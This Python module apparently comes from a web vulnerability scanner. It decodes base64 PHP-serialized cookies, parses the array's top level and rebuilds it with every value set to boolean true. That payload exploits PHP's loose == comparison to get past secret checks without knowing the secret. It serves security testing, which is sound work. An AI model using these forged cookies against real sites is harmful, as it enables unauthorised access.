"""Created: 2026-10-17 KST

Purpose: Read the top-level shape of a PHP serialized array and rebuild it with its values
replaced. Input is the decoded cookie text; output is the value spans and a rebuilt payload.
Dependencies: standard library.

Why this exists: a cookie that decodes to ``a:N:{...}`` proves the app unserializes
attacker-controlled bytes, and the fields it then compares are the attack surface. Replacing a
string value with boolean ``true`` satisfies PHP's loose ``==`` against any non-empty secret, so
the bypass needs no guessed value. Only the top level is read and anything nested or unfamiliar
makes the parse fail rather than guess - a wrong rebuild would send a corrupt cookie and read as
"not vulnerable".
"""

from __future__ import annotations

import base64
import binascii
import re
from urllib.parse import unquote

_ARRAY_RE = re.compile(r"^a:(\d+):\{")
_MAX_ENTRIES = 32

#: PHP's loose ``==`` holds between any non-empty string and boolean true, so this value
#: satisfies a secret comparison without knowing the secret.
TRUE_TOKEN = "b:1;"


def decode_base64(value: str) -> str | None:
    """Return the base64-decoded text of a cookie value, or ``None`` if it is not base64.

    Kept here so the detector and the probe agree on what counts as a candidate. The value is
    URL-decoded first: PHP's ``setcookie`` percent-encodes the base64 padding, and since base64
    never contains ``%`` this is safe. Without it ``%3D%3D`` contributes ``3`` and ``D`` to the
    decode - both are base64 alphabet characters - and silently corrupts the result.
    """
    raw = unquote((value or "").strip())
    if not raw:
        return None
    padded = raw + "=" * (-len(raw) % 4)
    try:
        return base64.b64decode(padded, validate=False).decode("utf-8", "replace")
    except (binascii.Error, ValueError):
        return None


def _read_token(payload: str, pos: int) -> tuple[int, int] | None:
    """Return the ``(start, end)`` span of one scalar token at *pos*, or ``None``.

    ``None`` covers both malformed input and the nested/object forms (``a:``, ``O:``) this
    module deliberately refuses to rewrite.
    """
    start = pos
    if payload.startswith("N;", pos):
        return start, pos + 2
    head = payload[pos : pos + 2]
    if head in ("i:", "b:", "d:"):
        end = payload.find(";", pos)
        return (start, end + 1) if end != -1 else None
    if head == "s:":
        colon = payload.find(":", pos + 2)
        if colon == -1:
            return None
        try:
            length = int(payload[pos + 2 : colon])
        except ValueError:
            return None
        if length < 0 or not payload.startswith('"', colon + 1):
            return None
        body_start = colon + 2
        body_end = body_start + length
        if not payload.startswith('";', body_end):
            return None
        return start, body_end + 2
    return None


def value_spans(payload: str) -> list[tuple[int, int]] | None:
    """Return the spans of the *value* tokens of a top-level PHP serialized array.

    Keys occupy the even positions and are left alone: rewriting them would change which field
    the app reads rather than its type.
    """
    text = payload or ""
    match = _ARRAY_RE.match(text)
    if not match:
        return None
    count = int(match.group(1))
    if count <= 0 or count > _MAX_ENTRIES:
        return None
    pos = match.end()
    spans: list[tuple[int, int]] = []
    for index in range(count * 2):
        token = _read_token(text, pos)
        if token is None:
            return None
        start, pos = token
        if index % 2:
            spans.append((start, pos))
    if text[pos:].strip() != "}":
        return None
    return spans


def rebuild(payload: str, spans: list[tuple[int, int]], token: str) -> str:
    """Return *payload* with every span replaced by *token*."""
    parts: list[str] = []
    last = 0
    for start, end in spans:
        parts.append(payload[last:start])
        parts.append(token)
        last = end
    parts.append(payload[last:])
    return "".join(parts)


def string_token(value: str) -> str:
    """Return the PHP serialized form of *value* as a string token."""
    encoded = value.encode("utf-8", "replace")
    return f's:{len(encoded)}:"{value}";'
